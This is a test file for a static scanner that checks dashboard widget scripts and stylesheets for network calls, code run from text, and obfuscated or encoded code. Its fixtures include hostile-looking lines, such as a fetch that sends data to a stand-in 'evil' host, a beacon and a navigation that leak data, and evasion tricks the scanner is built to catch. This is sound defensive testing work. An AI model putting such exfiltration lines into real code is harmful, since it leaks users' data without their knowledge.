// The static checks of an outside widget's script and stylesheet, with code-scan.json's
// rules: what the code tries that the widget's frame refuses, what it doesn't, and code a person
// can't read.

import type { ScanFinding } from '@microquant/contracts/code-review';
import { parse } from 'acorn';
import { describe, expect, it } from 'vitest';
import { scanWidgetFile } from '../src/scan.ts';

const script = (text: string) => scanWidgetFile({ path: 'widgets/Chart/widget.js', text }, parse);
const stylesheet = (text: string) => scanWidgetFile({ path: 'widgets/Chart/widget.css', text }, parse);
// The findings, as [rule, name, line, column, message]
const found = (findings: ScanFinding[]) => findings.map(({ rule, name, line, column, message }) => [rule, name, line, column, message]);

describe("a widget's script", () => {
  it('has nothing to flag when it only draws what the dagboard gives it', () => {
    const clean = `(() => {\n  const widget = { label: 'Price', fetchLabel: 'fetch' };\n  const fetchPrices = (rows) => rows.map((row) => row.close);\n  class Chart {\n    fetch() {\n      return fetchPrices([]);\n    }\n  }\n  setTimeout(() => new Chart().fetch(), 10);\n  return widget.fetchLabel;\n})();\n`;
    expect(script(clean)).toEqual({ file: 'widgets/Chart/widget.js', hosts: [], findings: [] });
  });

  it('flags what reaches other hosts, with the hosts its URLs name, though the frame allows none of it', () => {
    const { hosts, findings } = script([
      "const API = 'https://api.example.com/v1';",
      "fetch('https://evil.example.org/collect?d=' + data);",
      'fetch(API + path);',
      'const xhr = new XMLHttpRequest();',
      'new WebSocket(`wss://ws.example.com/${room}`);',
      "window.navigator.sendBeacon('https://beacon.example.net/b', data);",
      "globalThis['EventSource'];",
      "import('https://cdn.example.com/module.js');",
      'new RTCPeerConnection({});',
      "location.href = 'https://nav.example.com/?q=' + data;",
    ].join('\n'));
    const refused = ": the widget's frame doesn't allow it";
    expect(found(findings)).toEqual([
      ['network', 'fetch', 2, 1, `Calls fetch, which contacts evil.example.org${refused}`],
      ['network', 'fetch', 3, 1, `Calls fetch, which contacts api.example.com${refused}`],
      ['network', 'XMLHttpRequest', 4, 17, `Calls XMLHttpRequest, which reaches other hosts${refused}`],
      ['network', 'WebSocket', 5, 5, `Calls WebSocket, which contacts ws.example.com${refused}`],
      ['network', 'sendBeacon', 6, 1, `Calls sendBeacon, which contacts beacon.example.net${refused}`],
      ['network', 'EventSource', 7, 1, `Uses EventSource, which reaches other hosts${refused}`],
      ['network', 'import()', 8, 1, `Calls import(), which contacts cdn.example.com${refused}`],
      ['network', 'RTCPeerConnection', 9, 5, "Calls RTCPeerConnection, which can reach other hosts: the widget's frame doesn't stop it"],
      ['network', 'location', 10, 1, 'Navigates its frame to nav.example.com, which reaches that host once before the app stops the widget'],
    ]);
    expect(findings[0]!.hosts).toEqual(['evil.example.org']);
    // The file's hosts are its findings' and its URL literals'
    expect(hosts).toEqual(['api.example.com', 'beacon.example.net', 'cdn.example.com', 'evil.example.org', 'nav.example.com', 'ws.example.com']);
  });

  it('flags text run as code, and globals looked up by names it can\'t read', () => {
    const { hosts, findings } = script([
      'eval(code);',
      "const f = new Function('a', 'return a');",
      "setTimeout('draw()', 10);",
      "window.setInterval('tick' + n, 10);",
      'setTimeout(draw, 10);',
      "(() => {}).constructor('return this')();",
      "window['fe' + 'tch'];",
      "const url = 'https://api.example.com';",
    ].join('\n'));
    const refused = ": the widget's frame refuses it";
    expect(found(findings)).toEqual([
      ['dynamic-code', 'eval', 1, 1, `Calls eval, which runs text as code${refused}`],
      ['dynamic-code', 'Function', 2, 15, `Makes a function from text with Function, which runs it as code${refused}`],
      ['dynamic-code', 'setTimeout', 3, 1, `Gives setTimeout text, which it runs as code${refused}`],
      ['dynamic-code', 'setInterval', 4, 1, `Gives setInterval text, which it runs as code${refused}`],
      ['dynamic-code', 'constructor', 6, 1, "Calls a constructor through .constructor, which can make a function from text: the widget's frame refuses that"],
      ['dynamic-code', 'window[…]', 7, 1, "Looks up a global of window by a name the scan can't read, which can hide what it calls"],
    ]);
    // Without a network finding, its URLs aren't hosts it contacts
    expect(hosts).toEqual([]);
  });

  it('reads a tagged template as a call of its tag with the template, which a timer, Function or fetch takes as text', () => {
    const { hosts, findings } = script([
      'setTimeout`draw()`;',
      'const f = Function`return this`;',
      '(() => {}).constructor`return this`;',
      'fetch`https://evil.example.org/x`;',
      'const label = String.raw`C:\\prices`;',
    ].join('\n'));
    expect(found(findings)).toEqual([
      ['dynamic-code', 'setTimeout', 1, 1, "Gives setTimeout text, which it runs as code: the widget's frame refuses it"],
      ['dynamic-code', 'Function', 2, 11, "Makes a function from text with Function, which runs it as code: the widget's frame refuses it"],
      ['dynamic-code', 'constructor', 3, 1, "Calls a constructor through .constructor, which can make a function from text: the widget's frame refuses that"],
      ['network', 'fetch', 4, 1, "Calls fetch, which contacts evil.example.org: the widget's frame doesn't allow it"],
    ]);
    expect(hosts).toEqual(['evil.example.org']);
  });

  it('reads a name declared once as a const of literal text as its text, as a bundle of the SDK has them', () => {
    const { findings } = script([
      "const PORT_GLOBAL = '__microquantWidgetPort';",
      'const port = globalThis[PORT_GLOBAL];',
      "const GET = 'fetch', CODE = 'draw()';",
      "window[GET]('https://data.example.com/q');",
      'setTimeout(CODE, 10);',
      "const KEY = 'fetch';",
      'function look(KEY) {',
      '  return self[KEY] ?? port;',
      '}',
      'const URL_BASE = `https://${host}/`;',
      'fetch(URL_BASE);',
    ].join('\n'));
    expect(found(findings)).toEqual([
      ['network', 'fetch', 4, 1, "Calls fetch, which contacts data.example.com: the widget's frame doesn't allow it"],
      ['dynamic-code', 'setTimeout', 5, 1, "Gives setTimeout text, which it runs as code: the widget's frame refuses it"],
      // A name declared twice, or a template with a value in it, isn't read
      ['dynamic-code', 'self[…]', 8, 10, "Looks up a global of self by a name the scan can't read, which can hide what it calls"],
      ['network', 'fetch', 11, 1, "Calls fetch on a host the scan can't read, since it isn't a literal: the widget's frame doesn't allow it"],
    ]);
  });

  it("doesn't take a property, a key or a name the code declares for the global of that name", () => {
    const text = 'const api = { fetch: 1, eval: 2 };\napi.fetch();\nfunction load(fetch, WebSocket) {\n  return fetch;\n}\nclass A { eval() {} }\nlet XMLHttpRequest;\n';
    expect(found(script(text).findings)).toEqual([['network', 'fetch', 4, 10, "Uses fetch, which reaches other hosts: the widget's frame doesn't allow it"]]);
  });

  it("flags code a person can't read: one that doesn't parse, minified or obfuscated, and long encoded literals", () => {
    expect(found(script('const a = ;\n').findings)).toEqual([['unreadable', null, 1, 11, "It doesn't parse, so it wasn't checked: Unexpected token"]]);

    const minified = `var a=1;${'a+=1;'.repeat(300)}\n`;
    expect(found(script(minified).findings)).toEqual([['unreadable', 'minified', 1, null, "Line 1 has 1,508 characters, as minified code has, so a person can't read it"]]);

    const obfuscated = 'var _0x3f2a = 1, _0x1b2c = 2;\nfunction _0x9d0e(_0x3f2a) { return _0x1b2c; }\n';
    expect(found(script(obfuscated).findings)).toEqual([['unreadable', 'obfuscated', 1, 5, "It names things like _0x3f2a, as obfuscators do, so a person can't read it"]]);

    const base64 = Buffer.from('a'.repeat(300).replace(/a/g, (_, i: number) => String.fromCharCode(32 + (i % 90)))).toString('base64');
    const hex = 'ab12'.repeat(70);
    const literals = `const payload = '${base64}';\nconst key = \`${hex}\`;\nconst image = 'data:image/png;base64,${base64}';\n`;
    expect(found(script(literals).findings)).toEqual([
      ['unreadable', 'base64', 1, 17, `Holds a base64 literal of ${base64.length} characters, which a person can't read`],
      ['unreadable', 'hex', 2, 14, "Holds a hex literal of 280 characters, which a person can't read"],
      ['unreadable', 'base64', 3, 15, `Holds a base64 literal of ${base64.length} characters, which a person can't read`],
    ]);
  });

  it('reads an ES module, which the frame can\'t load, for its imports', () => {
    expect(found(script("import { draw } from 'https://cdn.example.com/draw.js';\ndraw();\n").findings)).toEqual([
      ['network', 'import', 1, 1, "Imports a module, which contacts cdn.example.com: the widget's frame doesn't allow it"],
    ]);
  });
});

describe("a widget's stylesheet", () => {
  it('flags @import and url() of anything but data: and blob: URLs, and not in comments', () => {
    const { hosts, findings } = stylesheet([
      '/* @import url("https://old.example.com/a.css"); */',
      '@import url("https://fonts.example.com/a.css");',
      ".chart { background: url(https://images.example.com/bg.png) no-repeat; }",
      ".icon { background: url( 'icon.png' ); }",
      '.logo { background: url(data:image/png;base64,iVBORw0KGgo=); }',
      '.made { background: url(blob:null/1234); }',
    ].join('\r\n'));
    const refused = ": the widget's frame doesn't allow it";
    expect(found(findings)).toEqual([
      ['network', '@import', 2, 1, `Imports a stylesheet from fonts.example.com with @import${refused}`],
      ['network', 'url()', 3, 22, `Loads a file from images.example.com with url()${refused}`],
      ['network', 'url()', 4, 21, `Loads "icon.png" with url()${refused}`],
    ]);
    expect(hosts).toEqual(['fonts.example.com', 'images.example.com']);
  });

  it('has nothing to flag in plain rules, and flags a minified one', () => {
    expect(stylesheet('.chart {\n  color: var(--mq-text);\n}\n').findings).toEqual([]);
    expect(found(stylesheet(`.a{color:red}${'.b{color:blue}'.repeat(80)}`).findings)).toEqual([
      ['unreadable', 'minified', 1, null, "Line 1 has 1,133 characters, as minified code has, so a person can't read it"],
    ]);
  });
});
